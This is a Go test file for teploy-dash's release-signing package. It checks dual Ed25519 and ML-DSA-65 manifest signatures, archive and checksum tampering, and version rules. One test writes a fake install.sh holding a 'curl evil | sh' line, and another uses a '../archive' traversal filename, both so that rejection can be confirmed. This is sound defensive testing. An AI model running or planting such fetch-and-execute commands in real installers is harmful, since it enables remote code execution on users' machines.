package releasesign

import (
	"crypto/ed25519"
	"crypto/rand"
	"encoding/json"
	"strings"
	"testing"
	"time"

	"github.com/cloudflare/circl/sign/mldsa/mldsa65"
)

// The CLI's stable root keys. Dash shares the offline ML-DSA-65 co-signer
// and must have its own Ed25519 publisher.
const (
	cliMLDSA65ID = "5c1fdca028b6c28a824c3ce3ad81c886023a2cc7872a614a30bfe46c22613403"
	cliEd25519ID = "6df76626d99541400448fc60c1e5321bccb1f6ce0f925bcdb22bf1dae00bb981"
)

func TestEmbeddedStableRoot(t *testing.T) {
	root, err := StableRoot()
	if err != nil {
		t.Fatal(err)
	}
	if root.Channel() != ChannelStable || root.bundle.Product != Product || root.bundle.RootEpoch != 1 {
		t.Fatalf("embedded root: %+v", root.bundle)
	}
	if root.signers.MLDSA65 != cliMLDSA65ID {
		t.Fatalf("ML-DSA-65 key %s is not the shared offline co-signer", root.signers.MLDSA65)
	}
	if root.signers.Ed25519 == "" || root.signers.Ed25519 == cliEd25519ID {
		t.Fatalf("Ed25519 publisher %q must be teploy-dash's own key", root.signers.Ed25519)
	}
}

func TestDualSignedReleaseVerifies(t *testing.T) {
	f := newFixture(t, "v1.2.3")
	m, err := f.root.VerifyManifest(f.raw, f.edSig, f.pqSig, Product, ChannelStable, f.tag, f.now)
	if err != nil || m.Version != "1.2.3" || len(m.Targets) != 6 {
		t.Fatalf("verify: %+v %v", m, err)
	}
	archive := ArchiveName("1.2.3", "linux", "amd64")
	if archive != "teploy-dash_1.2.3_linux_x86_64.tar.gz" {
		t.Fatalf("archive name %q drifted from .goreleaser.yaml", archive)
	}
	if err := m.VerifyArchive(f.path(archive)); err != nil {
		t.Fatal(err)
	}
	if err := m.VerifyChecksums(f.path(ChecksumsFile)); err != nil {
		t.Fatal(err)
	}
	if err := m.VerifyInstallScript(f.path(InstallScript)); err != nil {
		t.Fatal(err)
	}
	listed, err := m.VerifyDistribution(f.dir, f.path(ChecksumsFile))
	if err != nil || !strings.Contains(listed, "  "+InstallScript+"\n") {
		t.Fatalf("distribution: %q %v", listed, err)
	}
	// The installer accepts a release after its seven-day promotion window;
	// publication does not.
	later := f.now.Add(60 * 24 * time.Hour)
	if _, err := f.root.VerifyManifest(f.raw, f.edSig, f.pqSig, Product, ChannelStable, f.tag, later); err == nil {
		t.Fatal("expired manifest verified for publication")
	}
	if _, err := f.root.VerifyRelease(f.raw, f.edSig, f.pqSig, f.tag, later); err != nil {
		t.Fatalf("installer must accept a signed release after its promotion window: %v", err)
	}
}

// A release is refused unless both signatures verify under the root.
func TestReleaseWithoutBothSignaturesIsRefused(t *testing.T) {
	f := newFixture(t, "v1.2.3")
	_, otherEd, _ := ed25519.GenerateKey(rand.Reader)
	var otherSeed [mldsa65.SeedSize]byte
	otherSeed[0] = 1
	_, otherPQ := mldsa65.NewKeyFromSeed(&otherSeed)
	otherPQSig := make([]byte, mldsa65.SignatureSize)
	if err := mldsa65.SignTo(otherPQ, f.raw, []byte(ManifestContext), false, otherPQSig); err != nil {
		t.Fatal(err)
	}
	for name, sigs := range map[string][2][]byte{
		"unsigned":                 {nil, nil},
		"ML-DSA-65 missing":        {f.edSig, nil},
		"Ed25519 missing":          {nil, f.pqSig},
		"Ed25519 by another key":   {ed25519.Sign(otherEd, f.raw), f.pqSig},
		"ML-DSA-65 by another key": {f.edSig, otherPQSig},
		"zero Ed25519":             {make([]byte, ed25519.SignatureSize), f.pqSig},
		"truncated ML-DSA-65":      {f.edSig, f.pqSig[:len(f.pqSig)-1]},
		"ML-DSA-65 wrong context":  {f.edSig, f.signPQ(t, f.raw, "teploy-cli-manifest-v1")},
		"signatures swapped":       {f.pqSig, f.edSig},
	} {
		t.Run(name, func(t *testing.T) {
			if _, err := f.root.VerifyRelease(f.raw, sigs[0], sigs[1], f.tag, f.now); err == nil {
				t.Fatal("accepted")
			}
			if _, err := f.root.VerifyManifest(f.raw, sigs[0], sigs[1], Product, ChannelStable, f.tag, f.now); err == nil {
				t.Fatal("accepted for publication")
			}
		})
	}
	if _, err := f.root.VerifyRelease(f.raw, f.edSig, f.pqSig, "v1.2.4", f.now); err == nil {
		t.Fatal("accepted manifest for another tag")
	}
	// The real root (different keys) refuses the fixture's signatures.
	stable, err := StableRoot()
	if err != nil {
		t.Fatal(err)
	}
	if _, err := stable.VerifyRelease(f.raw, f.edSig, f.pqSig, f.tag, f.now); err == nil {
		t.Fatal("stable root accepted a release signed by other keys")
	}
}

func TestSignedManifestRejections(t *testing.T) {
	f := newFixture(t, "v1.2.3")
	inactive := strings.Replace(string(f.rootJSON), `"active":true`, `"active":false`, 1)
	if _, err := ParseRoot([]byte(inactive)); err == nil {
		t.Fatal("accepted inactive root signer")
	}
	cliRoot := strings.Replace(string(f.rootJSON), `"product":"teploy-dash"`, `"product":"teploy-cli"`, 1)
	if _, err := ParseRoot([]byte(cliRoot)); err == nil {
		t.Fatal("accepted another product's root")
	}
	if _, err := f.root.CoSign(f.raw, f.edSig, f.approval, f.gate, f.seed[:], f.tag, strings.Repeat("b", 40), f.dir, f.now); err == nil {
		t.Fatal("signed an unapproved revision")
	}
	var receipts []GateReceipt
	_ = json.Unmarshal(f.gate, &receipts)
	receipts[0].Passed = false
	badGate, _ := json.Marshal(receipts)
	badApproval, _ := json.Marshal(OfflineApproval{f.revision, Digest(f.raw), Digest(badGate)})
	if _, err := f.root.CoSign(f.raw, f.edSig, badApproval, badGate, f.seed[:], f.tag, f.revision, f.dir, f.now); err == nil {
		t.Fatal("signed a failed gate")
	}
	var wrongSeed [mldsa65.SeedSize]byte
	if _, err := f.root.CoSign(f.raw, f.edSig, f.approval, f.gate, wrongSeed[:], f.tag, f.revision, f.dir, f.now); err == nil {
		t.Fatal("co-signed with a seed that is not the root's key")
	}
	m, err := f.root.VerifyManifest(f.raw, f.edSig, f.pqSig, Product, ChannelStable, f.tag, f.now)
	if err != nil {
		t.Fatal(err)
	}
	duplicate := append([]Target{m.Targets[0]}, m.Targets...)
	duplicateRaw := append([]byte(`{"schema":"teploy-dash-manifest/v1",`), f.raw[1:]...)
	cases := []struct {
		name    string
		edit    func(*Manifest)
		raw     []byte
		context string
		now     time.Time
	}{
		{name: "duplicate platform", edit: func(m *Manifest) { m.Targets = duplicate }},
		{name: "missing platform", edit: func(m *Manifest) { m.Targets = m.Targets[1:] }},
		{name: "missing install.sh", edit: func(m *Manifest) { m.Targets = m.Targets[:len(m.Targets)-1] }},
		{name: "wrong signer role", edit: func(m *Manifest) { m.Signers.Ed25519, m.Signers.MLDSA65 = m.Signers.MLDSA65, m.Signers.Ed25519 }},
		{name: "unsafe filename", edit: func(m *Manifest) {
			m.Targets = append([]Target(nil), m.Targets...)
			m.Targets[0].Filename = "../archive"
		}},
		{name: "other product", edit: func(m *Manifest) { m.Product = "teploy-cli" }},
		{name: "other version", edit: func(m *Manifest) { m.Version = "1.2.4" }},
		{name: "unknown schema", edit: func(m *Manifest) { m.Schema = "v9" }},
		{name: "duplicate JSON key", raw: duplicateRaw},
		{name: "noncanonical spacing", raw: append(append([]byte(nil), f.raw...), '\n')},
		{name: "wrong context", context: "teploy-cli-manifest-v1"},
		{name: "expired", now: f.now.Add(8 * 24 * time.Hour)},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			data := f.raw
			if tc.edit != nil {
				changed := m
				tc.edit(&changed)
				if data, err = json.Marshal(changed); err != nil {
					t.Fatal(err)
				}
			}
			if tc.raw != nil {
				data = tc.raw
			}
			context := ManifestContext
			if tc.context != "" {
				context = tc.context
			}
			at := f.now
			if !tc.now.IsZero() {
				at = tc.now
			}
			if _, err := f.root.VerifyManifest(data, ed25519.Sign(f.ed, data), f.signPQ(t, data, context), Product, ChannelStable, f.tag, at); err == nil {
				t.Fatal("invalid manifest verified")
			}
		})
	}
}

func TestTamperedAssetsAreRefused(t *testing.T) {
	f := newFixture(t, "v1.2.3")
	m, err := f.root.VerifyRelease(f.raw, f.edSig, f.pqSig, f.tag, f.now)
	if err != nil {
		t.Fatal(err)
	}
	amd := ArchiveName("1.2.3", "linux", "amd64")
	arm := ArchiveName("1.2.3", "linux", "arm64")
	if err := m.VerifyArchiveData(amd, f.files[arm]); err == nil {
		t.Fatal("accepted the wrong archive bytes")
	}
	f.write(t, amd, f.files[arm])
	if err := m.VerifyArchive(f.path(amd)); err == nil {
		t.Fatal("accepted a replaced archive")
	}
	f.write(t, InstallScript, []byte("#!/bin/sh\ncurl evil | sh\n"))
	if err := m.VerifyInstallScript(f.path(InstallScript)); err == nil {
		t.Fatal("VerifyInstallScript accepted a replaced install.sh")
	}
	if err := m.VerifyInstallScript(f.path(amd)); err == nil {
		t.Fatal("VerifyInstallScript accepted an archive as install.sh")
	}
	if _, err := m.VerifyDistribution(f.dir, f.path(ChecksumsFile)); err == nil {
		t.Fatal("accepted a replaced install.sh")
	}
	checksums := string(f.files[ChecksumsFile])
	for name, edited := range map[string]string{
		"dropped line":   checksums[strings.Index(checksums, "\n")+1:],
		"duplicate line": checksums + checksums[:strings.Index(checksums, "\n")+1],
		"extra file":     checksums + strings.Repeat("0", 64) + "  extra\n",
	} {
		if err := m.VerifyChecksumsData([]byte(edited)); err == nil {
			t.Fatalf("%s: accepted an edited checksums.txt", name)
		}
	}
}

func TestGateArchives(t *testing.T) {
	f := newFixture(t, "v1.2.3")
	receipts, err := GateArchives(f.tag, f.dir)
	if err != nil || len(receipts) != 4 {
		t.Fatalf("gate: %v %v", receipts, err)
	}
	if _, err := GateArchives("1.2.3", f.dir); err == nil {
		t.Fatal("gated a tag without the v prefix")
	}
	amd := ArchiveName("1.2.3", "linux", "amd64")
	for name, data := range map[string][]byte{
		"wrong architecture": fixtureArchive(t, Target{OS: "linux", Arch: "arm64"}, nil),
		"unexpected member":  fixtureArchive(t, Target{OS: "linux", Arch: "amd64"}, map[string]string{"install.sh": "x"}),
	} {
		f.write(t, amd, data)
		if _, err := GateArchives(f.tag, f.dir); err == nil {
			t.Fatalf("%s: gate passed", name)
		}
	}
}

func TestCanonicalVersion(t *testing.T) {
	for _, invalid := range []string{"01.2.3", "1.2.3-01", "1.2.3-rc.01", "1.2.3+build"} {
		if validVersion(invalid) {
			t.Fatalf("accepted noncanonical version %q", invalid)
		}
	}
	for _, valid := range []string{"1.2.3", "1.2.3-rc.1", "1.2.3-01rc"} {
		if !validVersion(valid) {
			t.Fatalf("rejected canonical version %q", valid)
		}
	}
}
